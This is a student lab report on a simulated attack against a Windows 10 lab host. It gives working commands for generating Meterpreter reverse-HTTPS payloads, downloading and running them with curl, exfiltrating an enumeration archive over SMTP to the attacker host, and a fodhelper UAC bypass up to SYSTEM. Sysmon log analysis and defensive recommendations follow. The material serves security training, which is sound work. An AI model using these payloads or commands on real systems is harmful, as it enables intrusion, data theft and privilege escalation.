# SEC335 Lab: Post-Exploitation and Local Privilege Escalation Operations

**Tester:** Bran   
**Target Host:** `windows` (`10.0.17.62`)  
**Attacker Host:** `Kali` (`10.0.17.44`)  
**Objective:** Simulate initial access, enumeration, data exfiltration, and local privilege escalation against a Windows 10 target while documenting the techniques used throughout the attack.

---

# 1. Executive Summary

In this lab, I will conduct a Red Team operation covering initial access, reconnaissance, data exfiltration, and local privilege escalation. I will document the steps taken throughout each phase in a penetration testing report, including the methods used and the security vulnerabilities identified and exploited.

---

# 2. Phase 0 — RAT Development

**Objective:** Create two Meterpreter `reverse_https` RATs using ports above `12000` and configure a listener for the Phase 1 attack.

## 2.1 Payload Generation

Two `reverse_https` Meterpreter payloads were generated with `msfvenom`, each using a different listening port.

```bash
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=10.0.17.44 LPORT=12001 -f exe -o payload12001.exe

msfvenom -p windows/x64/meterpreter/reverse_https LHOST=10.0.17.44 LPORT=12002 -f exe -o payload12002.exe
```

Both payloads connect back to the Kali system at `10.0.17.44`. Ports `12001` and `12002` were selected because the lab required ports of `12000` or higher.
<img width="487" height="109" alt="payload-downloads" src="https://github.com/user-attachments/assets/bb9543e3-1557-49c2-b922-0d67b97f866a" />



---

## 2.2 Listener Configuration

A Metasploit multi-handler was configured for the first payload.

```text
msfconsole
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_https
set LHOST 10.0.17.44
set LPORT 12001
exploit -j
```

The handler was started as a background job and waited for the reverse HTTPS connection from the Windows target.

<img width="464" height="452" alt="Listener1" src="https://github.com/user-attachments/assets/475e4084-d4a6-40a7-afac-8507e52af571" />


---

## 2.3 Parameter Justifications

| Parameter | Value | Justification |
|---|---|---|
| Payload Module | `reverse_https` | Uses HTTPS for the Meterpreter connection rather than a basic raw TCP connection. |
| LHOST | `10.0.17.44` | IP address of the Kali attacker/C2 host receiving the reverse connection. |
| LPORT — RAT 1 | `12001` | Meets the requirement to use a listening port of at least `12000`. |
| LPORT — RAT 2 | `12002` | Provides a separate port for the second payload while still meeting the port requirement. |

---

# 3. Phase 1 — Initial Access and Payload Deployment

**Access Vector Used:** Option B — Darknet Credential Simulation

## 3.1 Vector Description and Premise

This phase simulated a scenario where the credentials for `champuser` were obtained from a third-party credential breach or darknet source. The stolen credentials were then used to authenticate directly to the Windows workstation through RDP.

Once authenticated, the RAT was downloaded from the Kali C2 server through the command line and executed on the target. This established the initial Meterpreter foothold as the standard user `champuser`.

---

## 3.2 Deployment

### RDP Authentication

The compromised `champuser` credentials were used to authenticate to the Windows target at `10.0.17.62`.

```bash
xfreerdp3 /u:champuser /p:<CHAMPUSER_PASSWORD> /v:10.0.17.62 /cert:ignore
```

<img width="703" height="436" alt="RDP" src="https://github.com/user-attachments/assets/90fecc52-624a-48ca-8839-3530e56b903d" />


### Payload Download

After authentication, the payload was downloaded from the Kali host at `10.0.17.44` using `curl.exe`.

```cmd
curl.exe -o C:\Users\champuser\Downloads\payload12001.exe http://10.0.17.44:8000/payload12001.exe
```

<img width="487" height="109" alt="payload-downloads" src="https://github.com/user-attachments/assets/9ac003ed-31d8-4d85-88c4-88b4bc882934" />


### Payload Execution

The downloaded RAT was then executed through the command line.

```cmd
C:\Users\champuser\Downloads\payload12001.exe
```

Executing the payload caused the Windows host to connect back to the Metasploit listener running on `Kali`.

---

## 3.3 Session Established on C2

After the payload executed, the Metasploit `sessions` output showed an active Meterpreter session between `Kali` and the Windows target.

<img width="607" height="234" alt="meterpreter_session_established" src="https://github.com/user-attachments/assets/00327c2a-4e70-4a17-ace8-5d79610ba3aa" />


### Session Field Breakdown

| Field | Meaning |
|---|---|
| ID | Unique number assigned to the active session. |
| Name | Optional name assigned to the session. |
| Type | Identifies the session type and target platform. |
| Information | Displays identifying information about the compromised session. |
| Connection | Shows the connection between the Kali C2 host and the Windows target. |

The session confirmed communication between `Kali` at `10.0.17.44` and `windows` at `10.0.17.62`.

---

## 3.4 Foothold Verification

The `getuid` command was used inside Meterpreter to verify that the session was running as the required standard user.

```text
getuid
```

Expected session identity:

```text
windows\champuser
```

This confirmed that the initial foothold was established as `champuser` and that privilege escalation had not yet occurred.


# 4. Phase 2 — Host Enumeration and Data Staging

## 4.1 Meterpreter Module Results

Several Meterpreter commands and modules were used to collect information about the Windows target.

| Module | Command | Key Findings |
|---|---|---|
| `sysinfo` | `sysinfo` | Collected the operating system version, build, architecture, and domain information. |
| `getuid` | `getuid` | Confirmed the current session was running under the `champuser` account. |
| `getprivs` | `getprivs` | Displayed the Windows privileges available to the current user token. |
| `ps` | `ps` | Listed active processes and provided information about running applications and services. |
| `checkvm` | `run post/windows/gather/checkvm` | Checked whether the target system was running inside a virtual machine. |
| `local_exploit_suggester` | `use post/multi/recon/local_exploit_suggester; set SESSION 1; run` | Identified possible local privilege escalation exploits that could apply to the target. |

<img width="381" height="238" alt="output_folder" src="https://github.com/user-attachments/assets/ce24673a-c0c2-4098-9202-b3e3c35fe075" />


---

## 4.2 Custom Enumeration Script

A custom enumeration script was also used to gather additional information from the Windows system. The script ran a series of native Windows commands and saved the results into separate text files inside `C:\temp`.

The collected information included the current user and privileges, running processes, active network connections, services, local users and groups, administrators, network configuration, firewall settings, ARP entries, SMB sessions, and general system information.

```cmd
whoami /all > C:\temp\01_user_groups_privileges.txt 2>&1

tasklist > C:\temp\02_running_processes.txt 2>&1

netstat -ano > C:\temp\03_network_connections.txt 2>&1

sc.exe query > C:\temp\04_running_services.txt 2>&1

net.exe user > C:\temp\05_local_users.txt 2>&1

net.exe localgroup > C:\temp\06_local_groups.txt 2>&1

net.exe localgroup Administrators > C:\temp\07_administrators.txt 2>&1

ipconfig /all > C:\temp\08_network_configuration.txt 2>&1

netsh advfirewall show allprofiles > C:\temp\09_firewall_policies.txt 2>&1

arp -a > C:\temp\10_arp_table.txt 2>&1

net.exe session > C:\temp\11_smb_sessions.txt 2>&1

systeminfo > C:\temp\12_system_information.txt 2>&1
```

The script was saved as a PowerShell file and executed on the Windows target.

```powershell
powershell C:\Users\champuser\Downloads\recon.ps1
```

The resulting text files were later used as the data set for compression and staging.

<img width="376" height="215" alt="enumeration_script" src="https://github.com/user-attachments/assets/78aef8f5-e2c9-422e-9f3c-ce0e2acc99f6" />


---

## 4.3 Data Compression / Staging

The enumeration output was compressed into a single archive using **7-Zip**. This made the collected information easier to stage for the exfiltration phase.

```cmd
"C:\Program Files\7-Zip\7z.exe" a C:\temp\enumCampaign.7z C:\temp\*.txt
```

The archive contained the 12 text files generated by the enumeration script.

<img width="381" height="238" alt="output_folder" src="https://github.com/user-attachments/assets/4b543a26-1ab2-4ddd-be95-fd67ce5f30f5" />


The completed archive was then left in `C:\temp` and prepared for exfiltration during the next phase.

## 5. Phase 3 — Non-Standard Data Exfiltration (15 pts)

**Method used:** SMTP

### 5.1 Technical Justification

SMTP (port 25) is a mail-transport protocol, not a web protocol, so it slips past monitoring that is tuned to inspect HTTP/HTTPS traffic. Security stacks that focus on web proxies, TLS inspection, and URL filtering generally do not apply the same scrutiny to outbound mail. Because sending a file over SMTP looks like a normal email with an attachment, the exfiltrated archive blends in with routine business mail flow rather than standing out as an anomalous web request.

### 5.2 Detection Discussion

A defender could detect this method by watching for SMTP traffic that does not go to a sanctioned mail server — for example, mail sent directly from a workstation to an arbitrary internal or external host on port 25, bypassing the corporate mail gateway. Other indicators include outbound connections to a listener on a non-standard or unexpected SMTP endpoint, unusual attachment types (such as `.7z` archives) leaving the environment, mail volume or timing that does not match the user's normal behavior, and PowerShell (`Send-MailMessage`) acting as the mail client instead of the user's email application.

### 5.3 Transfer and C2-Side Verification

**Transfer command on attacker side**

```bash
sudo python3 -m aiosmtpd -n -l 0.0.0.0:25 > /tmp/smtp_capture.txt
```

<img width="515" height="378" alt="SMTP_capture" src="https://github.com/user-attachments/assets/0336ef36-3f67-4b21-8efc-3ebac11dd700" />


**Transfer command on target side**

```powershell
Send-MailMessage -From "champuser@lab.local" -To "kali@lab.local" -Subject "enumexfiltration" -Body "All files attached" -Attachments "C:\temp\enumCampaign.7z" -Port 25 -SmtpServer "10.0.17.44"
```

**Decompression + integrity check on C2**

```bash
cat > /tmp/extract_smtp.py << 'EOF'
from email import message_from_string
import os
import re

SAVE_DIR = "/home/kali/Desktop/smtp_exfil/"
os.makedirs(SAVE_DIR, exist_ok=True)

# Read the captured SMTP output
with open('/tmp/smtp_capture.txt', 'r') as f:
    content = f.read()

# Extract the email content between DATA markers
match = re.search(r'b\'(.*?)\'', content, re.DOTALL)
if not match:
    # Try finding raw email content directly
    start = content.find('Content-Type:')
    email_content = content[start:]
else:
    email_content = match.group(1)

msg = message_from_string(email_content)
saved = 0
for part in msg.walk():
    if part.get_content_disposition() == 'attachment':
        filename = part.get_filename()
        data = part.get_payload(decode=True)
        filepath = os.path.join(SAVE_DIR, filename)
        with open(filepath, 'wb') as f:
            f.write(data)
        print(f"Saved: {filename} ({len(data)} bytes)")
        saved += 1

print(f"Done. Extracted {saved} attachments.")
EOF
```

**Run script**

```bash
sudo python3 /tmp/extract_smtp.py
```

<img width="514" height="382" alt="extraction" src="https://github.com/user-attachments/assets/9812d2b5-1e37-4060-b14d-9e6f975460e4" />


## 6. Phase 4 — Local Privilege Escalation (15 pts)

### 6.1 Vulnerability Identified

**Name / CVE:** UAC Bypass via Fodhelper; design flaw

**Root Cause:** A lack of registry validation and auto-elevation inheritance within the Windows Feature of `fodhelper.exe` allows us to bypass UAC through registry hijacking and trusted process spoofing. Because it is a default administrative binary in Windows and signed by Microsoft, it auto-elevates without displaying a UAC prompt.

**How It Bypasses Standard Controls:** When a user account belonging to the local Administrators group runs under a medium-integrity split token, UAC normally restricts privileged actions. By writing a custom execution payload into `HKCU\Software\Classes\ms-settings\Shell\Open\command` and invoking `fodhelper.exe`, the auto-elevating executable reads and executes the custom registry value under a High Integrity token, bypassing the UAC interaction prompt.

Once a session has been established with the first `reverse_https` payload, run these commands via msf to exploit the weakness:

```bash
use exploit/windows/local/bypassuac_fodhelper
set SESSION 1
set PAYLOAD windows/meterpreter/reverse_https
set LHOST 10.0.17.44
set LPORT 12003
exploit

meterpreter > getuid
meterpreter > getsystem
meterpreter > getuid
```

**Link to Phase 2 Enumeration:** Using `getprivs` to identify that champuser belongs to the `BUILTIN\Administrators` group was key. If the account were only an unprivileged user without local admin group membership, the UAC bypass vectors would not work.

### 6.2 Exploitation

```bash
msf exploit(windows/local/bypassuac_fodhelper) > sessions -i 2
[*] Starting interaction with 2 ...

meterpreter > getsystem
... got system via technique 1 (Named Pipe Impersonation (In Memory/Admin)).
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

### 6.3 C2-Side Verification (vssadmin)

```bash
shell
wmic shadowcopy call create Volume="C:\"

vssadmin list shadows
```

[SCREENSHOT: output confirming shadow copy exists via the SYSTEM-level session]

# 8. Phase 5 — Log Analysis and Detection Review (10 pts)

## 8.1 Sysmon Event ID 1 Findings

I reviewed the Windows Sysmon Operational logs in Event Viewer and filtered for Event ID 1 to identify process creation activity. These logs recorded executed commands, timestamps, parent processes, and the user accounts responsible.

| Timestamp (UTC) | Process | Parent Process | Command Line |
|---|---|---|---|
| 10/7/2026 11:14:05 PM | curl.exe | Not shown | `curl.exe -o "C:\Users\champuser\downloads\payload.exe" http://10.0.17.44:8000/payload.exe` |
| 10/7/2026 11:32:57 PM | cmd.exe | Not shown | `cmd.exe /c whoami /groups` |
| 10/6/2026 1:12:53 AM | whoami.exe | Not shown | `"C:\Windows\system32\whoami.exe" /all` |
| 9/30/2026 10:06:47 PM | NETSTAT.EXE | cmd.exe | `netstat -an` |
| 9/30/2026 3:19:27 AM | cmd.exe | powershell.exe | `C:\Windows\system32\cmd.exe` |
| 9/30/2026 3:21:56 AM | TrustedInstaller.exe | services.exe | `C:\Windows\servicing\TrustedInstaller.exe` |

**Note:** Timestamps above are taken from the Sysmon `UtcTime` fields. Some parent processes were not visible in the screenshots.

### Observations

- **curl.exe:** Recorded downloading `payload.exe` from the Kali machine at `10.0.17.44:8000` into the Windows user's Downloads folder.
- **cmd.exe:** Logged execution of `whoami /groups`, which identifies the security groups associated with the current user.
- **whoami.exe:** Captured the `/all` argument, which gathers detailed information about the current account, including privileges and group memberships.
- **NETSTAT.EXE:** Recorded `netstat -an`, displaying active connections and listening ports using numerical addresses.
- **PowerShell and CMD:** Sysmon showed `powershell.exe` launching `cmd.exe`, demonstrating how parent-child process relationships can help identify command execution chains.
- **TrustedInstaller.exe:** Captured a legitimate Windows servicing process launched by `services.exe`. This provides an example of normal system activity appearing alongside potentially suspicious events.

---

## 8.2 Detection Coverage Analysis

Sysmon Event ID 1 successfully captured several activities performed during the lab. The logs provide useful information about command execution, but not every recorded process is necessarily malicious.

### Likely Flagged

- **Executable Download:** The `curl.exe` command downloaded a Windows executable from `10.0.17.44:8000` into the Downloads directory. Security monitoring tools could flag this because executable downloads from network sources may indicate payload delivery.

- **User and Privilege Enumeration:** Commands such as `whoami /all` and `whoami /groups` can reveal account privileges and security group memberships. These are legitimate administrative commands, but they can also be used during post-exploitation reconnaissance.

- **Suspicious Process Relationships:** The logs show PowerShell launching CMD. Monitoring parent-child process activity can help identify unusual execution chains, especially when combined with suspicious command-line arguments.

### Less Likely to Be Flagged

- **NETSTAT.EXE:** Running `netstat -an` is common for troubleshooting network connections. By itself, this command may not generate a security alert.

- **TrustedInstaller.exe:** This is a legitimate Windows component used for system servicing. Its execution under `services.exe` is generally expected behavior.

- **Built-in Windows Commands:** Commands like `whoami`, `netstat`, and `cmd` are commonly used by administrators. Because they have legitimate purposes, detection tools may not flag them unless other suspicious activity occurs around the same time.

Overall, Sysmon captured useful process creation details, including exact command lines and parent processes. However, recording an event does not necessarily mean a security alert was triggered.

---

## 8.3 Suggested Improvement

- **Detection Logic Improvement:** Configure SIEM or EDR correlation rules to identify multiple reconnaissance commands executed within a short period. Monitoring unusual parent-child process relationships and executable downloads into user directories could help detect suspicious activity earlier.

- **Logging Improvement:** Enable PowerShell Script Block Logging and maintain detailed Sysmon process creation logs. This would provide better visibility into scripts, command execution, and potential post-exploitation behavior.

---

# 9. Recommendations

1. **Strengthen Authentication and Remote Access:** Require multi-factor authentication for remote access and administrative accounts. This reduces the risk of unauthorized access using compromised credentials.

2. **Restrict Unauthorized Execution:** Use Windows Defender Application Control or AppLocker to limit execution of unapproved applications, especially executables launched from user-writable directories such as Downloads. Review administrative privileges and UAC settings to reduce opportunities for privilege escalation.

3. **Improve Network Monitoring and PowerShell Auditing:** Restrict unnecessary outbound network connections and monitor suspicious downloads or transfers. Enable PowerShell Script Block Logging and review Sysmon events to help identify reconnaissance, suspicious process execution, and potential data exfiltration.